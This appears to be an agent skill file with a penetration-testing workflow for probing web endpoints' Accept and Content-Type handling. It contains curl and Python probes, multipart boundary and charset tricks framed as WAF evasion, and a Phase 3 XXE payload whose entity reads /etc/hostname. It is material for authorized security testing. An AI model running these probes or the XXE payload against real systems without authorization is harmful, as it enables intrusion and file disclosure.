---
name: content-type-negotiation-enumeration
description: >
  Testing Accept and Content-Type header handling, format injection (JSON to XML, form to
  JSON), content-type confusion, multipart boundary manipulation, and charset encoding
  attacks. Use when enumerating content type handling behavior in web application endpoints.
---

# Content-Type Negotiation Enumeration

## Purpose

Map how target endpoints process different Content-Type and Accept headers, identifying
format parsing inconsistencies, type confusion vulnerabilities, and unexpected parser
activation. Many applications accept multiple content types but only validate input for
the expected format, enabling attacks like JSON-to-XML conversion for XXE, form-to-JSON
for CSRF bypass, or charset encoding for WAF evasion. This skill systematically probes
content negotiation behavior across all endpoints.

## Prerequisites

- Authorized scope with target URLs confirmed
- curl or httpie for precise header manipulation
- Burp Suite with Content Type Converter extension
- Python 3.8+ with `requests`
- Sample payloads in JSON, XML, form-urlencoded, and multipart formats
- OWASP ZAP for automated scanning
- Understanding of MIME types and content negotiation (RFC 7231)

## Core Workflow

### Phase 1 -- Accept Header Enumeration

Discover which response formats each endpoint supports.

```bash
# Test common Accept header values
for accept in \
  "application/json" \
  "application/xml" \
  "text/xml" \
  "text/html" \
  "text/plain" \
  "application/yaml" \
  "application/x-yaml" \
  "text/csv" \
  "application/pdf" \
  "application/octet-stream" \
  "application/msgpack" \
  "application/x-protobuf" \
  "application/vnd.api+json" \
  "*/*"; do
  result=$(curl -s -o /dev/null -w "%{http_code}|%{content_type}|%{size_download}" \
    -H "Accept: ${accept}" https://TARGET/api/v1/users)
  echo "[${result}] Accept: ${accept}"
done

# Test quality factor negotiation
curl -sI -H "Accept: application/xml;q=0.9, application/json;q=0.8" https://TARGET/api/v1/users
curl -sI -H "Accept: text/html;q=1.0, application/json;q=0.5" https://TARGET/api/v1/users

# Test Accept with charset specification
curl -sI -H "Accept: application/json; charset=utf-8" https://TARGET/api/v1/users
curl -sI -H "Accept: application/json; charset=utf-16" https://TARGET/api/v1/users
curl -sI -H "Accept: application/json; charset=iso-8859-1" https://TARGET/api/v1/users
```

### Phase 2 -- Content-Type Request Handling

Test how endpoints process requests with different Content-Type headers.

```bash
# Baseline: Expected Content-Type
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json" \
  -d '{"username":"test","email":"test@test.com"}' | head -20

# Test JSON to form-urlencoded conversion
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=test&email=test@test.com" | head -20

# Test JSON to XML conversion (potential XXE)
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><username>test</username><email>test@test.com</email></root>' | head -20

curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: text/xml" \
  -d '<root><username>test</username><email>test@test.com</email></root>' | head -20

# Test multipart form-data
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: multipart/form-data; boundary=----test" \
  -d '------test\r\nContent-Disposition: form-data; name="username"\r\n\r\ntest\r\n------test--' | head -20

# Test with no Content-Type
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type:" \
  -d '{"username":"test"}' | head -20

# Test with garbage Content-Type
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: garbage/nonsense" \
  -d '{"username":"test"}' | head -20
```

### Phase 3 -- Format Injection Testing

Attempt to inject one format disguised as another.

```bash
# JSON endpoint accepting XML (XXE vector)
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json" \
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root><username>&xxe;</username></root>'

# JSON with XML Content-Type
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/xml" \
  -d '{"username":"test"}'

# YAML injection attempt
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/x-yaml" \
  -d 'username: test
email: test@test.com'

# Test Content-Type with parameters that alter parsing
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json; charset=utf-7" \
  -d '{"username":"test"}'

curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json; boundary=something" \
  -d '{"username":"test"}'

# Polyglot payloads that are valid in multiple formats
python3 -c "
import requests

target = 'https://TARGET/api/v1/users'

# JSON/form polyglot
polyglot = '{\"username\":\"test\"}&username=admin'
for ct in ['application/json', 'application/x-www-form-urlencoded']:
    r = requests.post(target, headers={'Content-Type': ct}, data=polyglot, timeout=10)
    print(f'Content-Type: {ct} -> {r.status_code} {r.text[:100]}')
"
```

### Phase 4 -- Multipart Boundary Manipulation

Test multipart parsing edge cases and boundary injection.

```bash
# Standard multipart
curl -s -X POST https://TARGET/api/v1/upload \
  -F "file=@test.txt" -F "username=test"

# Custom boundary characters
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: multipart/form-data; boundary=----EVIL" \
  --data-binary $'------EVIL\r\nContent-Disposition: form-data; name="username"\r\n\r\ntest\r\n------EVIL--'

# Double boundary specification
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: multipart/form-data; boundary=a; boundary=b" \
  --data-binary $'--a\r\nContent-Disposition: form-data; name="username"\r\n\r\ntest\r\n--a--'

# Boundary with special characters
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: multipart/form-data; boundary=\"test boundary\"" \
  --data-binary $'--test boundary\r\nContent-Disposition: form-data; name="username"\r\n\r\ntest\r\n--test boundary--'

# Nested multipart (multipart within multipart)
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: multipart/mixed; boundary=outer" \
  --data-binary $'--outer\r\nContent-Type: multipart/form-data; boundary=inner\r\n\r\n--inner\r\nContent-Disposition: form-data; name="username"\r\n\r\ntest\r\n--inner--\r\n--outer--'
```

### Phase 5 -- Charset Encoding Attacks

Test character set handling for parsing bypass and WAF evasion.

```bash
# UTF-7 encoding
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json; charset=utf-7" \
  -d '+ACI-username+ACI-:+ACI-test+ACI-'

# UTF-16 encoding
python3 -c "
import requests

target = 'https://TARGET/api/v1/users'
payload = '{\"username\":\"test\"}'.encode('utf-16')

r = requests.post(target,
    headers={'Content-Type': 'application/json; charset=utf-16'},
    data=payload, timeout=10)
print(f'UTF-16: {r.status_code} {r.text[:100]}')
"

# UTF-32 encoding
python3 -c "
import requests

target = 'https://TARGET/api/v1/users'
payload = '{\"username\":\"test\"}'.encode('utf-32')

r = requests.post(target,
    headers={'Content-Type': 'application/json; charset=utf-32'},
    data=payload, timeout=10)
print(f'UTF-32: {r.status_code} {r.text[:100]}')
"

# ISO-8859-1 with special characters
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json; charset=iso-8859-1" \
  -d '{"username":"test"}'

# Mismatched charset declaration and actual encoding
curl -s -X POST https://TARGET/api/v1/users \
  -H "Content-Type: application/json; charset=utf-16" \
  -d '{"username":"test"}'  # Actual UTF-8 body with UTF-16 declaration
```

### Phase 6 -- Content-Type Confusion Matrix

Systematically test every Content-Type against every endpoint.

```bash
python3 -c "
import requests
import json

target = 'https://TARGET'
endpoints = ['/api/v1/users', '/api/v1/search', '/login', '/api/v1/settings']
content_types = [
    'application/json',
    'application/xml',
    'text/xml',
    'application/x-www-form-urlencoded',
    'multipart/form-data; boundary=----test',
    'text/plain',
    'application/yaml',
    'application/x-yaml',
    'text/csv',
    'application/octet-stream',
    'application/soap+xml',
    'application/graphql',
    'application/x-amf',
    None  # No Content-Type header
]

payloads = {
    'application/json': json.dumps({'username': 'test'}),
    'application/xml': '<root><username>test</username></root>',
    'text/xml': '<root><username>test</username></root>',
    'application/x-www-form-urlencoded': 'username=test',
    'text/plain': 'username=test',
    'application/yaml': 'username: test',
    'application/x-yaml': 'username: test',
}

for ep in endpoints:
    print(f'\n=== {ep} ===')
    for ct in content_types:
        headers = {}
        if ct:
            headers['Content-Type'] = ct
        body = payloads.get(ct, '{\"username\":\"test\"}')
        
        try:
            r = requests.post(f'{target}{ep}', headers=headers, data=body, timeout=10)
            actual_ct = r.headers.get('Content-Type', 'N/A')[:40]
            print(f'  [{r.status_code}] CT: {ct or \"(none)\"} -> Response CT: {actual_ct} Len: {len(r.content)}')
        except Exception as e:
            print(f'  [ERR] CT: {ct or \"(none)\"} -> {str(e)[:60]}')
"
```

### Phase 7 -- Response Content-Type Validation

Verify that response Content-Type headers are consistent and not manipulable.

```bash
# Check if response Content-Type varies with request Accept
python3 -c "
import requests

target = 'https://TARGET/api/v1/users'
accept_types = [
    'application/json',
    'application/xml',
    'text/html',
    'text/plain',
    '*/*',
    'application/json, application/xml',
    'text/html, application/xhtml+xml',
]

for accept in accept_types:
    r = requests.get(target, headers={'Accept': accept}, timeout=10)
    resp_ct = r.headers.get('Content-Type', 'N/A')
    print(f'Accept: {accept:45s} -> Response CT: {resp_ct}')
    # Check for type mismatch that could enable sniffing
    if 'html' in resp_ct and 'json' in accept and 'html' not in accept:
        print('  ** UNEXPECTED HTML RESPONSE FOR JSON REQUEST **')
"

# Verify X-Content-Type-Options is set
curl -sI https://TARGET/api/v1/users | grep -i "x-content-type-options"

# Test Content-Type sniffing by browser
# Generate a URL that returns JSON without proper Content-Type
curl -s -H "Accept: text/html" "https://TARGET/api/v1/users" -D - | head -5
```

## Quick Reference

| Task | Command |
|------|---------|
| Accept header test | `curl -sI -H "Accept: application/xml" TARGET/api/users` |
| JSON to XML swap | `curl -s -X POST -H "Content-Type: application/xml" -d "<root/>" TARGET/api` |
| Form to JSON swap | `curl -s -X POST -H "Content-Type: application/json" -d '{}' TARGET/login` |
| UTF-7 encoding test | `curl -s -H "Content-Type: application/json; charset=utf-7" TARGET/api` |
| No Content-Type | `curl -s -X POST -H "Content-Type:" -d '{}' TARGET/api` |
| Multipart boundary | `curl -s -H "Content-Type: multipart/form-data; boundary=X" TARGET/` |
| Check nosniff header | `curl -sI TARGET/ \| grep x-content-type-options` |
| Response type check | `curl -sI -H "Accept: */*" TARGET/api/users \| grep content-type` |

## Constraints

- Only test content type handling within authorized scope
- Do not send actual XXE exploitation payloads -- use detection-only payloads
- Rate-limit requests to avoid triggering WAF or abuse protection
- Document which endpoints accept unexpected content types
- Record the full request and response for each content type test
- Note any endpoints where Content-Type is ignored (processes body regardless)
- Flag missing X-Content-Type-Options: nosniff as a finding
- Charset encoding tests may produce binary output -- handle gracefully
